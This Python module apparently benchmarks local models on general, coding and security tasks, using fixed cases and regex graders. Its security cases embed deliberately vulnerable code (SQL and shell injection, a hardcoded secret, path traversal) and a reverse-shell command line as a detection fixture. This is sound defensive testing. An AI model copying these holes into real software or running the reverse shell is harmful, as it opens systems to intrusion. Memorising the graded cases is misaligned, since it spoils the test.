"""Capability benchmarks for the orchestrated local models.

Each capability has fixed cases with deterministic graders, so no model judges
another. Passing makes a capability *validated* for one model digest. It never
approves the model: that remains an operator decision. The suites are small
screening tests, not proof of professional security competence.
"""
from __future__ import annotations

import re
import statistics
import sys as _sys
import threading
import time
from typing import Any, Callable

for _alias in ("models.local_benchmark", "backend.models.local_benchmark"):
    _sys.modules.setdefault(_alias, _sys.modules[__name__])

try:
    from . import evidence as ev, local_registry as registry, local_runtime as runtime, orchestrator
    from .local_models import CAPABILITIES, LOCAL_MODELS
    from .ollama_client import OllamaError
except ImportError:  # pragma: no cover - direct module import
    from models import evidence as ev, local_registry as registry, local_runtime as runtime, orchestrator  # type: ignore
    from models.local_models import CAPABILITIES, LOCAL_MODELS  # type: ignore
    from models.ollama_client import OllamaError  # type: ignore

SUITE = "vortex-local-2"
PASS_RATE = 0.8

Grader = Callable[[str, dict[str, Any] | None], bool]


def _has(*patterns: str) -> Grader:
    return lambda text, data: all(re.search(pattern, text, re.I) for pattern in patterns)


def _label(expected: str, *others: str) -> Grader:
    """The expected label is named, and no competing label is."""
    return lambda text, data: bool(re.search(rf"\b{expected}\b", text, re.I)) and not any(re.search(rf"\b{other}\b", text, re.I) for other in others)


def _summary(limit: int, *patterns: str) -> Grader:
    return lambda text, data: len(text.split()) <= limit and all(re.search(pattern, text, re.I) for pattern in patterns)


def _finding(*patterns: str, severity: str = "low") -> Grader:
    """A finding with a verified quote that names the expected issue."""
    floor = ev.SEVERITIES.index(severity)

    def grade(text: str, data: dict[str, Any] | None) -> bool:
        for item in (data or {}).get("findings", []):
            words = f"{item['title']} {item['category']} {item['explanation']}"
            if (ev.finding_status(item) == "supported" and item["category"] != "benign" and ev.SEVERITIES.index(item["severity"]) >= floor
                    and any(re.search(pattern, words, re.I) for pattern in patterns)):
                return True
        return False
    return grade


def _note(data: dict[str, Any] | None) -> str:
    """Why a valid structured reply failed: what it claimed, and whether it proved it."""
    found = [f"{item['title'][:40]} [{item['category']}, {item['severity']}, {ev.finding_status(item)}]" for item in (data or {}).get("findings", [])]
    return "wrong finding: " + "; ".join(found) if found else "no finding"


def _benign(text: str, data: dict[str, Any] | None) -> bool:
    """No false alarm: nothing above low severity on ordinary activity."""
    return data is not None and all(ev.SEVERITIES.index(item["severity"]) <= 1 or item["category"] == "benign" for item in data["findings"])


_SSH = "\n".join(f"Dec 20 03:1{n}:07 web1 sshd[81{n}]: Failed password for root from 203.0.113.9 port 4{n}122 ssh2" for n in range(6))
_BOOT = ("Dec 20 06:25:01 web1 CRON[911]: pam_unix(cron:session): session opened for user root\n"
         "Dec 20 06:25:03 web1 CRON[911]: pam_unix(cron:session): session closed for user root\n"
         "Dec 20 06:26:00 web1 systemd[1]: Finished Daily apt download activities.")
_NOTES = ("The nightly backup of the billing database failed on Tuesday because the disk on host db2 was full. "
          "The team removed old snapshots, freed 40 GB, and reran the backup successfully on Wednesday morning.")

# (id, prompt, evidence or None, grader)
CASES: dict[str, list[tuple[str, str, tuple[str, str] | None, Grader]]] = {
    "general": [
        ("command", "Which Linux command lists the files in a directory? Answer with the command name only.", None, _has(r"\bls\b")),
        ("arithmetic", "What is 17 + 25? Answer with the number only.", None, _has(r"\b42\b")),
        ("fact", "What is the capital of France? Answer in one word.", None, _has(r"\bparis\b")),
        ("port", "Which TCP port does HTTPS use by default? Answer with the number only.", None, _has(r"\b443\b")),
        ("logic", "All servers in rack A are offline. Server db1 is in rack A. Is db1 online or offline? Answer with one word.", None, _label("offline", "online")),
    ],
    "classification": [
        ("auth", "Classify this log line as exactly one of: AUTH, DISK, NETWORK. Line: 'sshd: Failed password for admin'. Answer with the label only.", None, _label("AUTH", "DISK", "NETWORK")),
        ("disk", "Classify this log line as exactly one of: AUTH, DISK, NETWORK. Line: 'No space left on device /dev/sda1'. Answer with the label only.", None, _label("DISK", "AUTH", "NETWORK")),
        ("network", "Classify this log line as exactly one of: AUTH, DISK, NETWORK. Line: 'eth0: link is down'. Answer with the label only.", None, _label("NETWORK", "AUTH", "DISK")),
        ("question", "Classify this text as exactly one of: QUESTION, COMMAND. Text: 'Restart the web server now.' Answer with the label only.", None, _label("COMMAND", "QUESTION")),
        ("question2", "Classify this text as exactly one of: QUESTION, COMMAND. Text: 'Why is the web server slow?' Answer with the label only.", None, _label("QUESTION", "COMMAND")),
    ],
    "summarization": [
        ("backup", "Summarise in at most two sentences: " + _NOTES, None, _summary(60, r"backup", r"disk|space|full")),
        ("change", "Summarise in one sentence: The firewall on host gw1 was updated on Friday. Port 8080 was closed because no service used it. Users reported no problems.", None, _summary(40, r"firewall|port", r"8080|closed")),
        ("meeting", "Summarise in one sentence: The migration to the new mail server moves from May to June because the vendor delivered the hardware late.", None, _summary(40, r"mail|migration", r"june|late|delay")),
        ("cpu", "Summarise in one sentence: CPU use on app3 rose to 98 percent after the 2.4 release. Rolling back to 2.3 returned it to 20 percent.", None, _summary(40, r"cpu|app3", r"roll|2\.3|release")),
        ("kernel", "Summarise in one sentence: The kernel update fixed the Wi-Fi driver crash, but a restart is still required on all laptops.", None, _summary(40, r"kernel|wi-?fi|driver", r"restart|reboot")),
    ],
    "coding": [
        ("sum", "Write a Python function named add that returns the sum of a and b. Reply with code only.", None, _has(r"def add\(\s*a\b.*b\b", r"return\s+\(?a\s*\+\s*b")),
        ("reverse", "Write a Python function named rev that returns the string s reversed. Reply with code only.", None, _has(r"def rev\(\s*s\b", r"\[::-1\]|reversed\(")),
        ("bug", "This Python code fails when the list is empty: 'avg = sum(x) / len(x)'. Which exception is raised? Answer with its name only.", None, _has(r"ZeroDivisionError")),
        ("bash", "Write one Bash command that counts the lines in the file app.log. Reply with the command only.", None, _has(r"wc\s+-l|grep\s+-c|awk")),
        ("sql", "Write one SQL query that selects all rows from the table users where age is over 30. Reply with SQL only.", None, _has(r"select\s+\*\s+from\s+users", r"where\s+age\s*>\s*30")),
    ],
    "security_coding": [
        ("sqli", "Review this code for vulnerabilities.", ("code", "def user(db, name):\n    return db.execute(\"SELECT * FROM users WHERE name='\" + name + \"'\")"), _finding(r"sql|injection", severity="medium")),
        ("shell", "Review this code for vulnerabilities.", ("code", "import os\ndef ping(host):\n    os.system('ping -c1 ' + host)"), _finding(r"command|shell|injection", severity="medium")),
        ("secret", "Review this code for vulnerabilities.", ("code", "DEBUG = False\nADMIN_LOGIN = 'admin'\nADMIN_CODE = 'hunter2-prod'\ndef login(code):\n    return code == ADMIN_CODE"), _finding(r"hard.?coded|credential|secret|plain", severity="medium")),
        ("path", "Review this code for vulnerabilities.", ("code", "def read(name):\n    return open('/srv/files/' + name).read()"), _finding(r"path|traversal", severity="medium")),
        ("safe", "Review this code for vulnerabilities. Report only real problems.", ("code", "def user(db, name):\n    return db.execute('SELECT * FROM users WHERE name=?', (name,))"), _benign),
    ],
    "security_analysis": [
        ("bruteforce", "Assess this log for a security incident.", ("log", _SSH), _finding(r"brute|failed|password|login", severity="medium")),
        ("benign", "Assess this log for a security incident. Report only real problems.", ("log", _BOOT), _benign),
        ("passwd", "Assess this file listing for a security problem.", ("command_output", "-rw-rw-rw- 1 root root 1893 Dec 20 10:01 /etc/passwd\n-rw-r----- 1 root shadow 1022 Dec 20 10:01 /etc/shadow"), _finding(r"permission|writ", severity="medium")),
        ("shell", "Assess this process listing for a security problem.", ("command_output", "www-data 4410 bash -i >& /dev/tcp/198.51.100.7/4444 0>&1\nroot 1 /sbin/init"), _finding(r"reverse|shell|backdoor|malware|remote", severity="high")),
        ("telnet", "Assess this listening-port list for a security problem.", ("command_output", "LISTEN 0.0.0.0:23 telnetd\nLISTEN 127.0.0.1:5432 postgres"), _finding(r"telnet|clear|plain|unencrypted", severity="medium")),
    ],
    "ids_risk": [
        ("scan", "Assess the risk of these IDS events.", ("ids_event", "alert src=198.51.100.7 dst=10.0.0.5 vertical port scan: 1200 distinct destination ports in 30s\nalert src=198.51.100.7 dst=10.0.0.6 vertical port scan: 1100 distinct destination ports in 30s"), _finding(r"scan|reconn", severity="medium")),
        ("beacon", "Assess the risk of these IDS events.", ("ids_event", "flow src=10.0.0.8 dst=203.0.113.50:443 every 60s for 14h, 512 bytes each\nalert src=10.0.0.8 C2 channel, confidence 0.95, threat level high"), _finding(r"c2|command|beacon|malware|control", severity="high")),
        ("quiet", "Assess the risk of these IDS events. Report only real problems.", ("ids_event", "flow src=10.0.0.9 dst=10.0.0.1:53 dns query time.example.org, answered\nflow src=10.0.0.9 dst=10.0.0.1:123 ntp, normal"), _benign),
        ("ssh", "Assess the risk of these IDS events.", ("ids_event", "alert src=203.0.113.9 dst=10.0.0.5:22 ssh password guessing: 340 failed logins in 5 min"), _finding(r"brute|guess|password|login", severity="medium")),
        ("exfil", "Assess the risk of these IDS events.", ("ids_event", "alert src=10.0.0.12 dst=192.0.2.77:443 large upload 48 GB at 03:10, first contact with this host"), _finding(r"exfil|upload|data", severity="medium")),
    ],
}

_JOB_LOCK = threading.Lock()
_JOB: dict[str, Any] = {"state": "idle"}
_CANCEL = threading.Event()


def run_benchmark(store: Any, settings: dict[str, Any], name: str, capabilities: list[str] | None = None, *,
                  cancel: threading.Event | None = None, progress: Callable[[str, int, int], None] | None = None) -> dict[str, Any]:
    """Benchmark one installed model. A failed or partial run validates nothing."""
    name = registry.require(name)
    wanted = list(dict.fromkeys(capabilities or LOCAL_MODELS[name]["intended"]))
    if any(item not in CASES for item in wanted):
        raise ValueError("unknown capability: use " + ", ".join(CAPABILITIES))
    client = registry.client_for(settings)
    model = next(row for row in registry.snapshot(store, settings, client=client)["models"] if row["name"] == name)
    if not model["available"]:
        raise ValueError(model["error"] or "The model is not installed and verified through Ollama.")
    if not model["enabled"]:
        raise ValueError("The model is disabled.")
    total, done, results = sum(len(CASES[item]) for item in wanted), 0, {}
    for capability in wanted:
        structured = capability in orchestrator.FINDINGS_CAPABILITIES
        cases: list[dict[str, Any]] = []
        speeds, walls = [], []
        last: dict[str, Any] = {"memory": {}, "context_tokens": None}
        for case_id, prompt, item, grade in CASES[capability]:
            if progress:
                progress(f"{capability}/{case_id}", done, total)
            evidence = [{"kind": item[0], "source": "benchmark", "content": item[1]}] if item else []
            # Same framing as real use, so a score predicts real behaviour.
            task, pasted = (prompt, evidence) if item else orchestrator.split_request(prompt)
            packet = ev.build_packet(task, pasted, task_type=capability)
            schema = ev.FINDINGS_SCHEMA if structured else None
            try:
                reply = runtime.infer(store, settings, model, orchestrator._messages(packet, schema, None), schema=schema, cancel=cancel, client=client)
            except OllamaError as exc:
                if exc.kind not in {"timeout", "repetition"}:
                    raise
                # Too slow or looping says something about this model: the case fails.
                walls.append(int(float(settings.get("local_ai_timeout_seconds") or 180) * 1000))
                cases.append({"id": case_id, "passed": False, "errors": [exc.detail], "wall_ms": walls[-1], "reply": ""})
                done += 1
                continue
            last = reply
            checked = ev.validate_reply(reply["text"], packet, schema=schema, done_reason=reply["done_reason"])
            passed = checked["ok"] and bool(grade(reply["text"], checked["data"]))
            metrics = reply["metrics"]
            walls.append(metrics["wall_ms"])
            if metrics.get("tokens_per_second"):
                speeds.append(metrics["tokens_per_second"])
            cases.append({"id": case_id, "passed": passed, "errors": checked["errors"][:3], "wall_ms": metrics["wall_ms"], "reply": reply["text"][:300],
                          "note": _note(checked["data"]) if structured and not passed else ""})
            done += 1
        good = sum(case["passed"] for case in cases)
        summary = {"median_ms": int(statistics.median(walls)), "max_ms": max(walls),
                   "tokens_per_second": round(statistics.mean(speeds), 2) if speeds else None,
                   "memory_mb": last["memory"].get("measured_mb"), "context_tokens": last["context_tokens"]}
        validated = good / len(cases) >= PASS_RATE
        registry.save_benchmark(store, name, capability, model["digest"], SUITE, good, len(cases), validated, summary, cases)
        results[capability] = {"passed": good, "total": len(cases), "validated": validated, "metrics": summary}
    return {"name": name, "digest": model["digest"], "suite": SUITE, "pass_rate_required": PASS_RATE, "results": results}


def job() -> dict[str, Any]:
    with _JOB_LOCK:
        return dict(_JOB)


def cancel_job() -> bool:
    with _JOB_LOCK:
        running = _JOB.get("state") == "running"
    if running:
        _CANCEL.set()
    return running


def start_job(store: Any, settings: dict[str, Any], name: str, capabilities: list[str] | None = None) -> dict[str, Any]:
    name = registry.require(name)
    if any(item not in CASES for item in capabilities or []):
        raise ValueError("unknown capability: use " + ", ".join(CAPABILITIES))
    with _JOB_LOCK:
        if _JOB.get("state") == "running":
            raise ValueError(f"A benchmark of {_JOB['name']} is already running.")
        _CANCEL.clear()
        _JOB.clear()
        _JOB.update({"state": "running", "name": name, "done": 0, "total": 0, "case": "", "started_at": time.time(), "error": None, "result": None})

    def progress(case: str, done: int, total: int) -> None:
        with _JOB_LOCK:
            _JOB.update({"case": case, "done": done, "total": total})

    def work() -> None:
        update: dict[str, Any]
        try:
            update = {"state": "completed", "result": run_benchmark(store, settings, name, capabilities, cancel=_CANCEL, progress=progress)}
        except OllamaError as exc:
            update = {"state": "cancelled" if exc.kind == "cancelled" else "failed", "error": exc.detail}
        except Exception as exc:
            update = {"state": "failed", "error": str(exc)[:300]}
        if update["state"] == "failed":
            registry.record_error(store, name, f"Benchmark failed: {update['error']}")
        with _JOB_LOCK:
            _JOB.update(update)

    threading.Thread(target=work, name="vortex-local-benchmark", daemon=True).start()
    return job()
